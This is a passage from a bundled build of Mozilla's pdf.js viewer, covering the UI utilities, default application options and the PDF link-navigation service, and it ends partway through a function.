/**
 * @licstart The following is the entire license notice for the
 * JavaScript code in this page
 *
 * Copyright 2022 Mozilla Foundation
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 *
 * @licend The above is the entire license notice for the
 * JavaScript code in this page
 */

/******/ (() => { // webpackBootstrap
/******/ 	"use strict";
/******/ 	var __webpack_modules__ = ([
/* 0 */,
/* 1 */
/***/ ((__unused_webpack_module, exports) => {



      Object.defineProperty(exports, "__esModule", ({
        value: true
      }));
      exports.animationStarted = exports.VERTICAL_PADDING = exports.UNKNOWN_SCALE = exports.TextLayerMode = exports.SpreadMode = exports.SidebarView = exports.ScrollMode = exports.SCROLLBAR_PADDING = exports.RenderingStates = exports.RendererType = exports.ProgressBar = exports.PresentationModeState = exports.OutputScale = exports.MIN_SCALE = exports.MAX_SCALE = exports.MAX_AUTO_SCALE = exports.DEFAULT_SCALE_VALUE = exports.DEFAULT_SCALE_DELTA = exports.DEFAULT_SCALE = exports.AutoPrintRegExp = void 0;
      exports.apiPageLayoutToViewerModes = apiPageLayoutToViewerModes;
      exports.apiPageModeToSidebarView = apiPageModeToSidebarView;
      exports.approximateFraction = approximateFraction;
      exports.backtrackBeforeAllVisibleElements = backtrackBeforeAllVisibleElements;
      exports.binarySearchFirstItem = binarySearchFirstItem;
      exports.docStyle = void 0;
      exports.getActiveOrFocusedElement = getActiveOrFocusedElement;
      exports.getPageSizeInches = getPageSizeInches;
      exports.getVisibleElements = getVisibleElements;
      exports.isPortraitOrientation = isPortraitOrientation;
      exports.isValidRotation = isValidRotation;
      exports.isValidScrollMode = isValidScrollMode;
      exports.isValidSpreadMode = isValidSpreadMode;
      exports.noContextMenuHandler = noContextMenuHandler;
      exports.normalizeWheelEventDelta = normalizeWheelEventDelta;
      exports.normalizeWheelEventDirection = normalizeWheelEventDirection;
      exports.parseQueryString = parseQueryString;
      exports.removeNullCharacters = removeNullCharacters;
      exports.roundToDivide = roundToDivide;
      exports.scrollIntoView = scrollIntoView;
      exports.watchScroll = watchScroll;
      const DEFAULT_SCALE_VALUE = "auto";
      exports.DEFAULT_SCALE_VALUE = DEFAULT_SCALE_VALUE;
      const DEFAULT_SCALE = 1.0;
      exports.DEFAULT_SCALE = DEFAULT_SCALE;
      const DEFAULT_SCALE_DELTA = 1.1;
      exports.DEFAULT_SCALE_DELTA = DEFAULT_SCALE_DELTA;
      const MIN_SCALE = 0.1;
      exports.MIN_SCALE = MIN_SCALE;
      const MAX_SCALE = 10.0;
      exports.MAX_SCALE = MAX_SCALE;
      const UNKNOWN_SCALE = 0;
      exports.UNKNOWN_SCALE = UNKNOWN_SCALE;
      const MAX_AUTO_SCALE = 1.25;
      exports.MAX_AUTO_SCALE = MAX_AUTO_SCALE;
      const SCROLLBAR_PADDING = 40;
      exports.SCROLLBAR_PADDING = SCROLLBAR_PADDING;
      const VERTICAL_PADDING = 5;
      exports.VERTICAL_PADDING = VERTICAL_PADDING;
      const RenderingStates = {
        INITIAL: 0,
        RUNNING: 1,
        PAUSED: 2,
        FINISHED: 3
      };
      exports.RenderingStates = RenderingStates;
      const PresentationModeState = {
        UNKNOWN: 0,
        NORMAL: 1,
        CHANGING: 2,
        FULLSCREEN: 3
      };
      exports.PresentationModeState = PresentationModeState;
      const SidebarView = {
        UNKNOWN: -1,
        NONE: 0,
        THUMBS: 1,
        OUTLINE: 2,
        ATTACHMENTS: 3,
        LAYERS: 4
      };
      exports.SidebarView = SidebarView;
      const RendererType = {
        CANVAS: "canvas",
        SVG: "svg"
      };
      exports.RendererType = RendererType;
      const TextLayerMode = {
        DISABLE: 0,
        ENABLE: 1
      };
      exports.TextLayerMode = TextLayerMode;
      const ScrollMode = {
        UNKNOWN: -1,
        VERTICAL: 0,
        HORIZONTAL: 1,
        WRAPPED: 2,
        PAGE: 3
      };
      exports.ScrollMode = ScrollMode;
      const SpreadMode = {
        UNKNOWN: -1,
        NONE: 0,
        ODD: 1,
        EVEN: 2
      };
      exports.SpreadMode = SpreadMode;
      const AutoPrintRegExp = /\bprint\s*\(/;
      exports.AutoPrintRegExp = AutoPrintRegExp;
      class OutputScale {
        constructor() {
          const pixelRatio = window.devicePixelRatio || 1;
          this.sx = pixelRatio;
          this.sy = pixelRatio;
        }
        get scaled() {
          return this.sx !== 1 || this.sy !== 1;
        }
      }
      exports.OutputScale = OutputScale;
      function scrollIntoView(element, spot, scrollMatches = false) {
        let parent = element.offsetParent;
        if (!parent) {
          console.error("offsetParent is not set -- cannot scroll");
          return;
        }
        let offsetY = element.offsetTop + element.clientTop;
        let offsetX = element.offsetLeft + element.clientLeft;
        while (parent.clientHeight === parent.scrollHeight && parent.clientWidth === parent.scrollWidth || scrollMatches && (parent.classList.contains("markedContent") || getComputedStyle(parent).overflow === "hidden")) {
          offsetY += parent.offsetTop;
          offsetX += parent.offsetLeft;
          parent = parent.offsetParent;
          if (!parent) {
            return;
          }
        }
        if (spot) {
          if (spot.top !== undefined) {
            offsetY += spot.top;
          }
          if (spot.left !== undefined) {
            offsetX += spot.left;
            parent.scrollLeft = offsetX;
          }
        }
        parent.scrollTop = offsetY;
      }
      function watchScroll(viewAreaElement, callback) {
        const debounceScroll = function (evt) {
          if (rAF) {
            return;
          }
          rAF = window.requestAnimationFrame(function viewAreaElementScrolled() {
            rAF = null;
            const currentX = viewAreaElement.scrollLeft;
            const lastX = state.lastX;
            if (currentX !== lastX) {
              state.right = currentX > lastX;
            }
            state.lastX = currentX;
            const currentY = viewAreaElement.scrollTop;
            const lastY = state.lastY;
            if (currentY !== lastY) {
              state.down = currentY > lastY;
            }
            state.lastY = currentY;
            callback(state);
          });
        };
        const state = {
          right: true,
          down: true,
          lastX: viewAreaElement.scrollLeft,
          lastY: viewAreaElement.scrollTop,
          _eventHandler: debounceScroll
        };
        let rAF = null;
        viewAreaElement.addEventListener("scroll", debounceScroll, true);
        return state;
      }
      function parseQueryString(query) {
        const params = new Map();
        for (const [key, value] of new URLSearchParams(query)) {
          params.set(key.toLowerCase(), value);
        }
        return params;
      }
      const NullCharactersRegExp = /\x00/g;
      const InvisibleCharactersRegExp = /[\x01-\x1F]/g;
      function removeNullCharacters(str, replaceInvisible = false) {
        if (typeof str !== "string") {
          console.error(`The argument must be a string.`);
          return str;
        }
        if (replaceInvisible) {
          str = str.replace(InvisibleCharactersRegExp, " ");
        }
        return str.replace(NullCharactersRegExp, "");
      }
      function binarySearchFirstItem(items, condition, start = 0) {
        let minIndex = start;
        let maxIndex = items.length - 1;
        if (maxIndex < 0 || !condition(items[maxIndex])) {
          return items.length;
        }
        if (condition(items[minIndex])) {
          return minIndex;
        }
        while (minIndex < maxIndex) {
          const currentIndex = minIndex + maxIndex >> 1;
          const currentItem = items[currentIndex];
          if (condition(currentItem)) {
            maxIndex = currentIndex;
          } else {
            minIndex = currentIndex + 1;
          }
        }
        return minIndex;
      }
      function approximateFraction(x) {
        if (Math.floor(x) === x) {
          return [x, 1];
        }
        const xinv = 1 / x;
        const limit = 8;
        if (xinv > limit) {
          return [1, limit];
        } else if (Math.floor(xinv) === xinv) {
          return [1, xinv];
        }
        const x_ = x > 1 ? xinv : x;
        let a = 0,
          b = 1,
          c = 1,
          d = 1;
        while (true) {
          const p = a + c,
            q = b + d;
          if (q > limit) {
            break;
          }
          if (x_ <= p / q) {
            c = p;
            d = q;
          } else {
            a = p;
            b = q;
          }
        }
        let result;
        if (x_ - a / b < c / d - x_) {
          result = x_ === x ? [a, b] : [b, a];
        } else {
          result = x_ === x ? [c, d] : [d, c];
        }
        return result;
      }
      function roundToDivide(x, div) {
        const r = x % div;
        return r === 0 ? x : Math.round(x - r + div);
      }
      function getPageSizeInches({
        view,
        userUnit,
        rotate
      }) {
        const [x1, y1, x2, y2] = view;
        const changeOrientation = rotate % 180 !== 0;
        const width = (x2 - x1) / 72 * userUnit;
        const height = (y2 - y1) / 72 * userUnit;
        return {
          width: changeOrientation ? height : width,
          height: changeOrientation ? width : height
        };
      }
      function backtrackBeforeAllVisibleElements(index, views, top) {
        if (index < 2) {
          return index;
        }
        let elt = views[index].div;
        let pageTop = elt.offsetTop + elt.clientTop;
        if (pageTop >= top) {
          elt = views[index - 1].div;
          pageTop = elt.offsetTop + elt.clientTop;
        }
        for (let i = index - 2; i >= 0; --i) {
          elt = views[i].div;
          if (elt.offsetTop + elt.clientTop + elt.clientHeight <= pageTop) {
            break;
          }
          index = i;
        }
        return index;
      }
      function getVisibleElements({
        scrollEl,
        views,
        sortByVisibility = false,
        horizontal = false,
        rtl = false
      }) {
        const top = scrollEl.scrollTop,
          bottom = top + scrollEl.clientHeight;
        const left = scrollEl.scrollLeft,
          right = left + scrollEl.clientWidth;
        function isElementBottomAfterViewTop(view) {
          const element = view.div;
          const elementBottom = element.offsetTop + element.clientTop + element.clientHeight;
          return elementBottom > top;
        }
        function isElementNextAfterViewHorizontally(view) {
          const element = view.div;
          const elementLeft = element.offsetLeft + element.clientLeft;
          const elementRight = elementLeft + element.clientWidth;
          return rtl ? elementLeft < right : elementRight > left;
        }
        const visible = [],
          ids = new Set(),
          numViews = views.length;
        let firstVisibleElementInd = binarySearchFirstItem(views, horizontal ? isElementNextAfterViewHorizontally : isElementBottomAfterViewTop);
        if (firstVisibleElementInd > 0 && firstVisibleElementInd < numViews && !horizontal) {
          firstVisibleElementInd = backtrackBeforeAllVisibleElements(firstVisibleElementInd, views, top);
        }
        let lastEdge = horizontal ? right : -1;
        for (let i = firstVisibleElementInd; i < numViews; i++) {
          const view = views[i],
            element = view.div;
          const currentWidth = element.offsetLeft + element.clientLeft;
          const currentHeight = element.offsetTop + element.clientTop;
          const viewWidth = element.clientWidth,
            viewHeight = element.clientHeight;
          const viewRight = currentWidth + viewWidth;
          const viewBottom = currentHeight + viewHeight;
          if (lastEdge === -1) {
            if (viewBottom >= bottom) {
              lastEdge = viewBottom;
            }
          } else if ((horizontal ? currentWidth : currentHeight) > lastEdge) {
            break;
          }
          if (viewBottom <= top || currentHeight >= bottom || viewRight <= left || currentWidth >= right) {
            continue;
          }
          const hiddenHeight = Math.max(0, top - currentHeight) + Math.max(0, viewBottom - bottom);
          const hiddenWidth = Math.max(0, left - currentWidth) + Math.max(0, viewRight - right);
          const fractionHeight = (viewHeight - hiddenHeight) / viewHeight,
            fractionWidth = (viewWidth - hiddenWidth) / viewWidth;
          const percent = fractionHeight * fractionWidth * 100 | 0;
          visible.push({
            id: view.id,
            x: currentWidth,
            y: currentHeight,
            view,
            percent,
            widthPercent: fractionWidth * 100 | 0
          });
          ids.add(view.id);
        }
        const first = visible[0],
          last = visible.at(-1);
        if (sortByVisibility) {
          visible.sort(function (a, b) {
            const pc = a.percent - b.percent;
            if (Math.abs(pc) > 0.001) {
              return -pc;
            }
            return a.id - b.id;
          });
        }
        return {
          first,
          last,
          views: visible,
          ids
        };
      }
      function noContextMenuHandler(evt) {
        evt.preventDefault();
      }
      function normalizeWheelEventDirection(evt) {
        let delta = Math.hypot(evt.deltaX, evt.deltaY);
        const angle = Math.atan2(evt.deltaY, evt.deltaX);
        if (-0.25 * Math.PI < angle && angle < 0.75 * Math.PI) {
          delta = -delta;
        }
        return delta;
      }
      function normalizeWheelEventDelta(evt) {
        let delta = normalizeWheelEventDirection(evt);
        const MOUSE_DOM_DELTA_PIXEL_MODE = 0;
        const MOUSE_DOM_DELTA_LINE_MODE = 1;
        const MOUSE_PIXELS_PER_LINE = 30;
        const MOUSE_LINES_PER_PAGE = 30;
        if (evt.deltaMode === MOUSE_DOM_DELTA_PIXEL_MODE) {
          delta /= MOUSE_PIXELS_PER_LINE * MOUSE_LINES_PER_PAGE;
        } else if (evt.deltaMode === MOUSE_DOM_DELTA_LINE_MODE) {
          delta /= MOUSE_LINES_PER_PAGE;
        }
        return delta;
      }
      function isValidRotation(angle) {
        return Number.isInteger(angle) && angle % 90 === 0;
      }
      function isValidScrollMode(mode) {
        return Number.isInteger(mode) && Object.values(ScrollMode).includes(mode) && mode !== ScrollMode.UNKNOWN;
      }
      function isValidSpreadMode(mode) {
        return Number.isInteger(mode) && Object.values(SpreadMode).includes(mode) && mode !== SpreadMode.UNKNOWN;
      }
      function isPortraitOrientation(size) {
        return size.width <= size.height;
      }
      const animationStarted = new Promise(function (resolve) {
        window.requestAnimationFrame(resolve);
      });
      exports.animationStarted = animationStarted;
      const docStyle = document.documentElement.style;
      exports.docStyle = docStyle;
      function clamp(v, min, max) {
        return Math.min(Math.max(v, min), max);
      }
      class ProgressBar {
        #classList = null;
        #percent = 0;
        #visible = true;
        constructor(id) {
          const bar = document.getElementById(id);
          this.#classList = bar.classList;
        }
        get percent() {
          return this.#percent;
        }
        set percent(val) {
          this.#percent = clamp(val, 0, 100);
          if (isNaN(val)) {
            this.#classList.add("indeterminate");
            return;
          }
          this.#classList.remove("indeterminate");
          docStyle.setProperty("--progressBar-percent", `${this.#percent}%`);
        }
        setWidth(viewer) {
          if (!viewer) {
            return;
          }
          const container = viewer.parentNode;
          const scrollbarWidth = container.offsetWidth - viewer.offsetWidth;
          if (scrollbarWidth > 0) {
            docStyle.setProperty("--progressBar-end-offset", `${scrollbarWidth}px`);
          }
        }
        hide() {
          if (!this.#visible) {
            return;
          }
          this.#visible = false;
          this.#classList.add("hidden");
        }
        show() {
          if (this.#visible) {
            return;
          }
          this.#visible = true;
          this.#classList.remove("hidden");
        }
      }
      exports.ProgressBar = ProgressBar;
      function getActiveOrFocusedElement() {
        let curRoot = document;
        let curActiveOrFocused = curRoot.activeElement || curRoot.querySelector(":focus");
        while (curActiveOrFocused?.shadowRoot) {
          curRoot = curActiveOrFocused.shadowRoot;
          curActiveOrFocused = curRoot.activeElement || curRoot.querySelector(":focus");
        }
        return curActiveOrFocused;
      }
      function apiPageLayoutToViewerModes(layout) {
        let scrollMode = ScrollMode.VERTICAL,
          spreadMode = SpreadMode.NONE;
        switch (layout) {
          case "SinglePage":
            scrollMode = ScrollMode.PAGE;
            break;
          case "OneColumn":
            break;
          case "TwoPageLeft":
            scrollMode = ScrollMode.PAGE;
          case "TwoColumnLeft":
            spreadMode = SpreadMode.ODD;
            break;
          case "TwoPageRight":
            scrollMode = ScrollMode.PAGE;
          case "TwoColumnRight":
            spreadMode = SpreadMode.EVEN;
            break;
        }
        return {
          scrollMode,
          spreadMode
        };
      }
      function apiPageModeToSidebarView(mode) {
        switch (mode) {
          case "UseNone":
            return SidebarView.NONE;
          case "UseThumbs":
            return SidebarView.THUMBS;
          case "UseOutlines":
            return SidebarView.OUTLINE;
          case "UseAttachments":
            return SidebarView.ATTACHMENTS;
          case "UseOC":
            return SidebarView.LAYERS;
        }
        return SidebarView.NONE;
      }

      /***/
    }),
/* 2 */
/***/ ((__unused_webpack_module, exports) => {



      Object.defineProperty(exports, "__esModule", ({
        value: true
      }));
      exports.compatibilityParams = exports.OptionKind = exports.AppOptions = void 0;
      const compatibilityParams = Object.create(null);
      exports.compatibilityParams = compatibilityParams;
      {
        const userAgent = navigator.userAgent || "";
        const platform = navigator.platform || "";
        const maxTouchPoints = navigator.maxTouchPoints || 1;
        const isAndroid = /Android/.test(userAgent);
        const isIOS = /\b(iPad|iPhone|iPod)(?=;)/.test(userAgent) || platform === "MacIntel" && maxTouchPoints > 1;
        (function checkCanvasSizeLimitation() {
          if (isIOS || isAndroid) {
            compatibilityParams.maxCanvasPixels = 5242880;
          }
        })();
      }
      const OptionKind = {
        VIEWER: 0x02,
        API: 0x04,
        WORKER: 0x08,
        PREFERENCE: 0x80
      };
      exports.OptionKind = OptionKind;
      const defaultOptions = {
        annotationEditorMode: {
          value: 0,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        annotationMode: {
          value: 2,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        cursorToolOnLoad: {
          value: 0,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        defaultZoomValue: {
          value: "",
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        disableHistory: {
          value: false,
          kind: OptionKind.VIEWER
        },
        disablePageLabels: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        enablePermissions: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        enablePrintAutoRotate: {
          value: true,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        enableScripting: {
          value: true,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        externalLinkRel: {
          value: "noopener noreferrer nofollow",
          kind: OptionKind.VIEWER
        },
        externalLinkTarget: {
          value: 0,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        historyUpdateUrl: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        ignoreDestinationZoom: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        imageResourcesPath: {
          value: "./images/",
          kind: OptionKind.VIEWER
        },
        maxCanvasPixels: {
          value: 16777216,
          kind: OptionKind.VIEWER
        },
        forcePageColors: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        pageColorsBackground: {
          value: "Canvas",
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        pageColorsForeground: {
          value: "CanvasText",
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        pdfBugEnabled: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        printResolution: {
          value: 150,
          kind: OptionKind.VIEWER
        },
        sidebarViewOnLoad: {
          value: -1,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        scrollModeOnLoad: {
          value: -1,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        spreadModeOnLoad: {
          value: -1,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        textLayerMode: {
          value: 1,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        useOnlyCssZoom: {
          value: false,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        viewerCssTheme: {
          value: 0,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        viewOnLoad: {
          value: 0,
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        },
        cMapPacked: {
          value: true,
          kind: OptionKind.API
        },
        cMapUrl: {
          value: "../web/cmaps/",
          kind: OptionKind.API
        },
        disableAutoFetch: {
          value: false,
          kind: OptionKind.API + OptionKind.PREFERENCE
        },
        disableFontFace: {
          value: false,
          kind: OptionKind.API + OptionKind.PREFERENCE
        },
        disableRange: {
          value: false,
          kind: OptionKind.API + OptionKind.PREFERENCE
        },
        disableStream: {
          value: false,
          kind: OptionKind.API + OptionKind.PREFERENCE
        },
        docBaseUrl: {
          value: "",
          kind: OptionKind.API
        },
        enableXfa: {
          value: true,
          kind: OptionKind.API + OptionKind.PREFERENCE
        },
        fontExtraProperties: {
          value: false,
          kind: OptionKind.API
        },
        isEvalSupported: {
          value: true,
          kind: OptionKind.API
        },
        isOffscreenCanvasSupported: {
          value: true,
          kind: OptionKind.API
        },
        maxImageSize: {
          value: -1,
          kind: OptionKind.API
        },
        pdfBug: {
          value: false,
          kind: OptionKind.API
        },
        standardFontDataUrl: {
          value: "../web/standard_fonts/",
          kind: OptionKind.API
        },
        verbosity: {
          value: 1,
          kind: OptionKind.API
        },
        workerPort: {
          value: null,
          kind: OptionKind.WORKER
        },
        workerSrc: {
          value: "../build/pdf.worker.js",
          kind: OptionKind.WORKER
        }
      };
      {
        defaultOptions.defaultUrl = {
          // value: "compressed.tracemonkey-pldi-09.pdf",
          value: "output.pdf",
          kind: OptionKind.VIEWER
        };
        defaultOptions.disablePreferences = {
          value: false,
          kind: OptionKind.VIEWER
        };
        defaultOptions.locale = {
          value: navigator.language || "en-US",
          kind: OptionKind.VIEWER
        };
        defaultOptions.renderer = {
          value: "canvas",
          kind: OptionKind.VIEWER + OptionKind.PREFERENCE
        };
        defaultOptions.sandboxBundleSrc = {
          value: "../build/pdf.sandbox.js",
          kind: OptionKind.VIEWER
        };
      }
      const userOptions = Object.create(null);
      class AppOptions {
        constructor() {
          throw new Error("Cannot initialize AppOptions.");
        }
        static get(name) {
          const userOption = userOptions[name];
          if (userOption !== undefined) {
            return userOption;
          }
          const defaultOption = defaultOptions[name];
          if (defaultOption !== undefined) {
            return compatibilityParams[name] ?? defaultOption.value;
          }
          return undefined;
        }
        static getAll(kind = null) {
          const options = Object.create(null);
          for (const name in defaultOptions) {
            const defaultOption = defaultOptions[name];
            if (kind) {
              if ((kind & defaultOption.kind) === 0) {
                continue;
              }
              if (kind === OptionKind.PREFERENCE) {
                const value = defaultOption.value,
                  valueType = typeof value;
                if (valueType === "boolean" || valueType === "string" || valueType === "number" && Number.isInteger(value)) {
                  options[name] = value;
                  continue;
                }
                throw new Error(`Invalid type for preference: ${name}`);
              }
            }
            const userOption = userOptions[name];
            options[name] = userOption !== undefined ? userOption : compatibilityParams[name] ?? defaultOption.value;
          }
          return options;
        }
        static set(name, value) {
          userOptions[name] = value;
        }
        static setAll(options) {
          for (const name in options) {
            userOptions[name] = options[name];
          }
        }
        static remove(name) {
          delete userOptions[name];
        }
        static _hasUserOptions() {
          return Object.keys(userOptions).length > 0;
        }
      }
      exports.AppOptions = AppOptions;

      /***/
    }),
/* 3 */
/***/ ((__unused_webpack_module, exports, __webpack_require__) => {



      Object.defineProperty(exports, "__esModule", ({
        value: true
      }));
      exports.SimpleLinkService = exports.PDFLinkService = exports.LinkTarget = void 0;
      var _ui_utils = __webpack_require__(1);
      const DEFAULT_LINK_REL = "noopener noreferrer nofollow";
      const LinkTarget = {
        NONE: 0,
        SELF: 1,
        BLANK: 2,
        PARENT: 3,
        TOP: 4
      };
      exports.LinkTarget = LinkTarget;
      function addLinkAttributes(link, {
        url,
        target,
        rel,
        enabled = true
      } = {}) {
        if (!url || typeof url !== "string") {
          throw new Error('A valid "url" parameter must provided.');
        }
        const urlNullRemoved = (0, _ui_utils.removeNullCharacters)(url);
        if (enabled) {
          link.href = link.title = urlNullRemoved;
        } else {
          link.href = "";
          link.title = `Disabled: ${urlNullRemoved}`;
          link.onclick = () => {
            return false;
          };
        }
        let targetStr = "";
        switch (target) {
          case LinkTarget.NONE:
            break;
          case LinkTarget.SELF:
            targetStr = "_self";
            break;
          case LinkTarget.BLANK:
            targetStr = "_blank";
            break;
          case LinkTarget.PARENT:
            targetStr = "_parent";
            break;
          case LinkTarget.TOP:
            targetStr = "_top";
            break;
        }
        link.target = targetStr;
        link.rel = typeof rel === "string" ? rel : DEFAULT_LINK_REL;
      }
      class PDFLinkService {
        #pagesRefCache = new Map();
        constructor({
          eventBus,
          externalLinkTarget = null,
          externalLinkRel = null,
          ignoreDestinationZoom = false
        } = {}) {
          this.eventBus = eventBus;
          this.externalLinkTarget = externalLinkTarget;
          this.externalLinkRel = externalLinkRel;
          this.externalLinkEnabled = true;
          this._ignoreDestinationZoom = ignoreDestinationZoom;
          this.baseUrl = null;
          this.pdfDocument = null;
          this.pdfViewer = null;
          this.pdfHistory = null;
        }
        setDocument(pdfDocument, baseUrl = null) {
          this.baseUrl = baseUrl;
          this.pdfDocument = pdfDocument;
          this.#pagesRefCache.clear();
        }
        setViewer(pdfViewer) {
          this.pdfViewer = pdfViewer;
        }
        setHistory(pdfHistory) {
          this.pdfHistory = pdfHistory;
        }
        get pagesCount() {
          return this.pdfDocument ? this.pdfDocument.numPages : 0;
        }
        get page() {
          return this.pdfViewer.currentPageNumber;
        }
        set page(value) {
          this.pdfViewer.currentPageNumber = value;
        }
        get rotation() {
          return this.pdfViewer.pagesRotation;
        }
        set rotation(value) {
          this.pdfViewer.pagesRotation = value;
        }
        get isInPresentationMode() {
          return this.pdfViewer.isInPresentationMode;
        }
        #goToDestinationHelper(rawDest, namedDest = null, explicitDest) {
          const destRef = explicitDest[0];
          let pageNumber;
          if (typeof destRef === "object" && destRef !== null) {
            pageNumber = this._cachedPageNumber(destRef);
            if (!pageNumber) {
              this.pdfDocument.getPageIndex(destRef).then(pageIndex => {
                this.cachePageRef(pageIndex + 1, destRef);
                this.#goToDestinationHelper(rawDest, namedDest, explicitDest);
              }).catch(() => {
                console.error(`PDFLinkService.#goToDestinationHelper: "${destRef}" is not ` + `a valid page reference, for dest="${rawDest}".`);
              });
              return;
            }
          } else if (Number.isInteger(destRef)) {
            pageNumber = destRef + 1;
          } else {
            console.error(`PDFLinkService.#goToDestinationHelper: "${destRef}" is not ` + `a valid destination reference, for dest="${rawDest}".`);
            return;
          }
          if (!pageNumber || pageNumber < 1 || pageNumber > this.pagesCount) {
            console.error(`PDFLinkService.#goToDestinationHelper: "${pageNumber}" is not ` + `a valid page number, for dest="${rawDest}".`);
            return;
          }
          if (this.pdfHistory) {
            this.pdfHistory.pushCurrentPosition();
            this.pdfHistory.push({
              namedDest,
              explicitDest,
              pageNumber
            });
          }
          this.pdfViewer.scrollPageIntoView({
            pageNumber,
            destArray: explicitDest,
            ignoreDestinationZoom: this._ignoreDestinationZoom
          });
        }
        async goToDestination(dest) {
          if (!this.pdfDocument) {
            return;
          }
          let namedDest, explicitDest;
          if (typeof dest === "string") {
            namedDest = dest;
            explicitDest = await this.pdfDocument.getDestination(dest);
          } else {
            namedDest = null;
            explicitDest = await dest;
          }
          if (!Array.isArray(explicitDest)) {
            console.error(`PDFLinkService.goToDestination: "${explicitDest}" is not ` + `a valid destination array, for dest="${dest}".`);
            return;
          }
          this.#goToDestinationHelper(dest, namedDest, explicitDest);
        }
        goToPage(val) {
          if (!this.pdfDocument) {
            return;
          }
          const pageNumber = typeof val === "string" && this.pdfViewer.pageLabelToPageNumber(val) || val | 0;
          if (!(Number.isInteger(pageNumber) && pageNumber > 0 && pageNumber <= this.pagesCount)) {
            console.error(`PDFLinkService.goToPage: "${val}" is not a valid page.`);
            return;
          }
          if (this.pdfHistory) {
            this.pdfHistory.pushCurrentPosition();
            this.pdfHistory.pushPage(pageNumber);
          }
          this.pdfViewer.scrollPageIntoView({
            pageNumber
          });
        }
        addLinkAttributes(link, url, newWindow = false) {
          addLinkAttributes(link, {
            url,
            target: newWindow ? LinkTarget.BLANK : this.externalLinkTarget,
            rel: this.externalLinkRel,
            enabled: this.externalLinkEnabled
          });
        }
        getDestinationHash(dest) {
          if (typeof dest === "string") {
            if (dest.length > 0) {
              return this.getAnchorUrl("#" + escape(dest));
            }
          } else if (Array.isArray(dest)) {
            const str = JSON.stringify(dest);
            if (str.length > 0) {
              return this.getAnchorUrl("#" + escape(str));
            }
          }
          return this.getAnchorUrl("");
        }
        getAnchorUrl(anchor) {
          return (this.baseUrl || "") + anchor;
        }
        setHash(hash) {
          if (!this.pdfDocument) {
            return;
          }
          let pageNumber, dest;
          if (hash.includes("=")) {
            const params = (0, _ui_utils.parseQueryString)(hash);
            if (params.has("search")) {
              this.eventBus.dispatch("findfromurlhash", {
                source: this,
                query: params.get("search").replace(/"/g, ""),
                phraseSearch: params.get("phrase") === "true"
              });
            }
            if (params.has("page")) {
              pageNumber = params.get("page") | 0 || 1;
            }
            if (params.has("zoom")) {
              const zoomArgs = params.get("zoom").split(",");
              const zoomArg = zoomArgs[0];
              const zoomArgNumber = parseFloat(zoomArg);
              if (!zoomArg.includes("Fit")) {
                dest = [null, {
                  name: "XYZ"
                }, zoomArgs.length > 1 ? zoomArgs[1] | 0 : null, zoomArgs.length > 2 ? zoomArgs[2] | 0 : null, zoomArgNumber ? zoomArgNumber / 100 : zoomArg];
              } else {
                if (zoomArg === "Fit" || zoomArg === "FitB") {
                  dest = [null, {
                    name: zoomArg
                  }];
                } else if (zoomArg === "FitH" || zoomArg === "FitBH" || zoomArg === "FitV" || zoomArg === "FitBV") {
                  dest = [null, {
                    name: zoomArg
                  }, zoomArgs.length > 1 ? zoomArgs[1] | 0 : null];
                } else if (zoomArg === "FitR") {
                  if (zoomArgs.length !== 5) {
                    console.error('PDFLinkService.setHash: Not enough parameters for "FitR".');
                  } else {
                    dest = [null, {
                      name: zoomArg
                    }, zoomArgs[1] | 0, zoomArgs[2] | 0, zoomArgs[3] | 0, zoomArgs[4] | 0];
                  }
                } else {
                  console.error(`PDFLinkService.setHash: "${zoomArg}" is not a valid zoom value.`);
                }
              }
            }
            if (dest) {
              this.pdfViewer.scrollPageIntoView({
                pageNumber: pageNumber || this.page,
                destArray: dest,
                allowNegativeOffset: true
              });
            } else if (pageNumber) {
              this.page = pageNumber;
            }
            if (params.has("pagemode")) {
              this.eventBus.dispatch("pagemode", {
                source: this,
                mode: params.get("pagemode")
              });
            }
            if (params.has("nameddest")) {
              this.goToDestination(params.get("nameddest"));
            }
          } else {
            dest = unescape(hash);
            try {
              dest = JSON.parse(dest);
              if (!Array.isArray(dest)) {
                dest = dest.toString();
              }
            } catch (ex) { }
            if (typeof dest === "string" || PDFLinkService.#isValidExplicitDestination(dest)) {
              this.goToDestination(dest);
              return;
            }
            console.error(`PDFLinkService.setHash: "${unescape(hash)}" is not a valid destination.`);
          }
        }
        executeNamedAction(action) {
          switch (action) {
            case "GoBack":
              this.pdfHistory?.back();
              break;
            case "GoForward":
              this.pdfHistory?.forward();
              break;
            case "NextPage":
              this.pdfViewer.nextPage();
              break;
            case "PrevPage":
              this.pdfViewer.previousPage();
              break;
            case "LastPage":
              this.page = this.pagesCount;
              break;
            case "FirstPage":
              this.page = 1;
              break;
            default:
              break;
          }
          this.eventBus.dispatch("namedaction", {
            source: this,
